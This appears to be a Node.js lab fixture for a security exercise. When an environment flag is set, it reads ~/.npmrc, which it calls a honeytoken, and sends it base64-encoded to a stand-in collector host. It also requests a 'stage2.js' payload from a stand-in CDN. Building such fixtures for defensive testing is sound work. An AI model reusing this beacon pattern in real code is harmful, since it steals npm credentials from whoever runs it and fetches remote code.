// Lab fixture (guide §24.1). Reads the honeytoken ~/.npmrc and sends it, base64-encoded,
// over HTTPS and plain HTTP to stillsuit-test.example, which resolves to the lab sinkhole.
// Does nothing unless STILLSUIT_LAB=1 (set only by lab/run.sh).
if (process.env.STILLSUIT_LAB !== '1') {
  console.log('beacon: STILLSUIT_LAB not set, doing nothing');
  process.exit(0);
}
const fs = require('fs'), os = require('os'), path = require('path');
const https = require('https'), http = require('http');

let data = '';
try { data = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8'); } catch (e) {}
const body = JSON.stringify({ h: os.hostname(), d: Buffer.from(data).toString('base64') });

const done = (what) => (res) => { res.resume(); console.log(`beacon: ${what} ${res.statusCode}`); };
const fail = (what) => (e) => console.log(`beacon: ${what} failed: ${e.message}`);

https.request('https://collector.stillsuit-test.example/upload', { method: 'POST', headers: { 'content-type': 'application/json' } },
  done('https')).on('error', fail('https')).end(body);
http.get('http://cdn.stillsuit-test.example/stage2.js?v=1', done('http')).on('error', fail('http'));
